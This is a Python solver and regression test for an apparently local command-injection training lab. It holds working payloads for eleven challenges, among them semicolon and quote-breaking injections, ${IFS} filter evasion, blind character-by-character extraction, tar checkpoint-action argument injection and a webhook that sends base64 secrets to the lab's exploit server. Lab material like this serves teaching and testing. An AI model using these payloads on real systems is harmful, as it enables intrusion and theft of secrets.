#!/usr/bin/env python3
"""Solves every challenge of the command injection lab the intended way, over HTTP only.

    python3 labs/command-injection/tests/solve.py                # all eleven
    python3 labs/command-injection/tests/solve.py blind label    # only these

It is the lab's regression test and, read top to bottom, a compact walkthrough. Spoilers.
"""
import base64
import os
import re
import sys
import time
import urllib.parse

sys.path.insert(0, os.path.join(os.path.dirname(os.path.abspath(__file__)), "..", "..", "..", "tests"))
from labkit import Client, FLAG_RE  # noqa: E402

LAB = "command-injection"
APP = os.environ.get("CMDI_APP_URL", "http://127.0.0.1:8240")
EXPLOIT = os.environ.get("CMDI_EXPLOIT_URL", "http://localhost:8241")
URLS = [APP, EXPLOIT]

web = Client(APP)


def need(condition, message):
    if not condition:
        raise AssertionError(message)


def run(tool, **fields):
    """Runs a tool: (True, output) or (False, the refusal)."""
    answer = web.post("/api/" + tool, fields).json()
    return bool(answer.get("ok")), answer.get("output") if answer.get("ok") else answer.get("error", "")


def out(tool, **fields):
    ok, text = run(tool, **fields)
    need(ok, "%s refused: %s" % (tool, text[:160]))
    return text


def one_flag(text, what):
    found = set(FLAG_RE.findall(text))
    need(len(found) == 1, "%s: expected one flag, found %d in %r" % (what, len(found), text[:160]))
    return found.pop()


# 1 ---------------------------------------------------------------------------------------
def check():
    """The address is pasted into the command line: a semicolon starts a second command."""
    need("HTTP 200" in out("check", url=APP + "/"), "the tool should work on a real address")
    return one_flag(out("check", url="x; cat secret.txt"), "check")


# 2 ---------------------------------------------------------------------------------------
def quoted():
    """Inside double quotes: close them, add a command, open them again."""
    need("matches: 3" in out("quoted", term="checkout"), "the search should work")
    need("matches: 0" in out("quoted", term="x; cat secret.txt"), "inside the quotes a semicolon is only text")
    return one_flag(out("quoted", term='x"; cat secret.txt; echo "'), "quoted")


# 3 ---------------------------------------------------------------------------------------
def validated():
    """It has to contain an IP address. Nobody said it had to end there."""
    need(not run("validated", address="; cat secret.txt")[0], "something that is not an address should be refused")
    return one_flag(out("validated", address="127.0.0.1; cat secret.txt"), "validated")


# 4 ---------------------------------------------------------------------------------------
def blind():
    """Only yes or no comes back, and it is the exit status of the last command: ask one question at a time."""
    need(out("blind", name="localhost").startswith("Yes") and out("blind", name="nope.invalid").startswith("No"), "the tool should answer yes and no")
    started = time.monotonic()
    out("blind", name="localhost; sleep 2")
    need(time.monotonic() - started > 1.8, "a sleep should delay the answer")
    known = "FLAG{cmdi_"
    need(out("blind", name="localhost; grep -q '^%s' secret.txt" % known).startswith("Yes"), "the key should start like every flag of this lab")
    while not known.endswith("}"):
        for guess in "0123456789abcdef}":
            if out("blind", name="localhost; grep -q '^%s' secret.txt" % (known + guess)).startswith("Yes"):
                known += guess
                break
        else:
            raise AssertionError("no character fits after %r" % known)
    return known


# 5 ---------------------------------------------------------------------------------------
def report():
    """Nothing comes back, but the report it writes is served by the website: put the key in the report."""
    said = out("report", title="x; cat secret.txt")
    need("FLAG{" not in said, "the tool should only say where the report will be")
    path = re.search(r"/reports/[0-9a-f]+\.txt", said).group(0)
    for _ in range(20):
        page = web.get(path)
        if FLAG_RE.search(page.text):
            return one_flag(page.text, "report")
        time.sleep(0.3)
    raise AssertionError("the report never showed the key")


# 6 ---------------------------------------------------------------------------------------
def webhook():
    """No output, no delay, no file: the request itself carries the key to the exploit server."""
    started = time.monotonic()
    said = out("webhook", url="x; sleep 3")
    need(time.monotonic() - started < 2 and "FLAG{" not in said, "the webhook should be sent in the background")
    server = Client(EXPLOIT)
    server.post("/_/clear", headers={"Accept": "application/json"})
    out("webhook", url="%s/hook?d=$(base64 -w0 secret.txt)" % EXPLOIT)
    try:
        for _ in range(20):
            for hit in server.get("/_/state.json").json()["hits"]:
                if hit["uri"].startswith("/hook?d="):
                    return one_flag(base64.b64decode(urllib.parse.unquote(hit["uri"].split("=", 1)[1])).decode(), "webhook")
            time.sleep(0.3)
    finally:
        server.post("/_/clear", headers={"Accept": "application/json"})
    raise AssertionError("the key never arrived at the exploit server")


# 7 ---------------------------------------------------------------------------------------
def words():
    """No spaces and no cat, no secret: ${IFS} is a space, a backslash splits a word, ? stands for a letter."""
    need(out("words", page="oncall.md").strip().endswith("pages/oncall.md"), "the tool should count a real page")
    for refused in ("oncall.md; id", "oncall.md;cat${IFS}/etc/passwd", "oncall.md;tac${IFS}secret.txt"):
        need(not run("words", page=refused)[0], "%r should be refused" % refused)
    return one_flag(out("words", page="oncall.md;c\\at${IFS}s?cret.txt"), "words")


# 8 ---------------------------------------------------------------------------------------
def chars():
    """Every separator is refused except the one nobody types: a new line."""
    for refused in ("exports; id", "exports|id", "exports&&id", "$(id)", "`id`"):
        need(not run("chars", folder=refused)[0], "%r should be refused" % refused)
    return one_flag(out("chars", folder="exports\ncat secret.txt"), "chars")


# 9 ---------------------------------------------------------------------------------------
def backup():
    """No shell, so no separators. But a folder name that starts with -- is an option of tar."""
    need("Backup written" in out("backup", folders="notes,invoices"), "a normal backup should work")
    need("FLAG{" not in out("backup", folders="notes; cat secret.txt"), "without a shell a semicolon is part of a file name")
    return one_flag(out("backup", folders="notes,--checkpoint=1,--checkpoint-action=exec=cat /srv/nightshift/backup/secret.txt"), "backup")


# 10 --------------------------------------------------------------------------------------
def hidden():
    """The service is checked against a list. The form has a second field, commented out, that is not."""
    need(not run("hidden", service="web; id")[0], "the service should come from the list")
    page = web.get("/tool/hidden").text
    need(re.search(r'<!--.*name="tag"', page), "the page should still carry the commented-out field")
    need("FLAG{" not in out("hidden", service="web", tag="; cat secret.txt"), "spaces are removed from the tag")
    return one_flag(out("hidden", service="web", tag=";cat${IFS}secret.txt"), "hidden")


# 11 --------------------------------------------------------------------------------------
def label():
    """Quoted, blind, 32 characters and no spaces: $( ) runs inside the quotes, < and > need no spaces, and one folder is public."""
    for refused in ("a b", "a;id", "x" * 33, "a|b", "a&b", "a\nb"):
        need(not run("label", text=refused)[0], "%r should be refused" % refused)
    need(out("label", text="$(cat<secret.txt)") == "Printed.", "the printer should say nothing else")
    need("rack-" in web.get("/labels/naming.txt").text, "the shared folder should be served")
    need(web.get("/labels/printed.log").status == 404, "the print log should not be served")
    name = "k" + os.urandom(3).hex()
    out("label", text="$(cat<secret.txt>shared/%s)" % name)
    return one_flag(web.get("/labels/" + name).text, "label")


CHALLENGES = [
    ("check", check), ("quoted", quoted), ("validated", validated), ("blind", blind), ("report", report), ("webhook", webhook),
    ("words", words), ("chars", chars), ("backup", backup), ("hidden", hidden), ("label", label),
]


# What must NOT work: a command run by one tool must not read another tool's key.
def isolation():
    problems = []
    everything = "cat /srv/nightshift/*/secret.txt /var/lib/websec/seed/* 2>&1"
    shells = {
        "check": {"url": "x; " + everything},
        "quoted": {"term": 'x"; %s; echo "' % everything},
        "validated": {"address": "127.0.0.1; " + everything},
        "chars": {"folder": "exports\n" + everything.replace(" 2>&1", "")},
        "hidden": {"service": "web", "tag": ";" + everything.replace(" 2>&1", "").replace(" ", "${IFS}")},
    }
    for tool, fields in shells.items():
        ok, text = run(tool, **fields)
        found = set(FLAG_RE.findall(text or ""))
        if not ok or len(found) != 1:
            problems.append("a command run by %s reads %d keys instead of its own" % (tool, len(found)))
    for path in ("/reports/..%2f..%2fcheck%2fsecret.txt", "/labels/..%2fsecret.txt", "/labels/..%2fprinted.log", "/labels/printed.log", "/reports/"):
        if FLAG_RE.search(web.get(path).text):
            problems.append("%s serves a key" % path)
    if not os.environ.get("WEBSEC_HARNESS"):
        ok, text = run("check", url="x; cat /run/websec/registry/*.json 2>&1")
        if "hashes" in (text or ""):
            problems.append("a tool can read the hub's registry")
    return problems


def solve_all(only=None):
    """Returns (challenge, flag, seconds, error) rows, plus one row per isolation problem."""
    results = []
    for slug, solver in CHALLENGES:
        if only and slug not in only:
            continue
        started = time.monotonic()
        try:
            flag = solver()
            error = None if flag and FLAG_RE.fullmatch(flag) else "no flag came back"
        except Exception as problem:  # noqa: BLE001
            flag, error = None, "%s: %s" % (type(problem).__name__, problem)
        results.append((slug, flag, time.monotonic() - started, error))
    if not only:
        try:
            problems = isolation()
        except Exception as problem:  # noqa: BLE001
            problems = ["%s: %s" % (type(problem).__name__, problem)]
        results += [("isolation", None, 0.0, problem) for problem in problems]
    return results


if __name__ == "__main__":
    failed = 0
    for slug, flag, seconds, error in solve_all(set(sys.argv[1:])):
        if error:
            failed += 1
        print("%-4s %-14s %5.1fs  %s" % ("FAIL" if error else "ok", slug, seconds, error or flag or ""))
    sys.exit(1 if failed else 0)
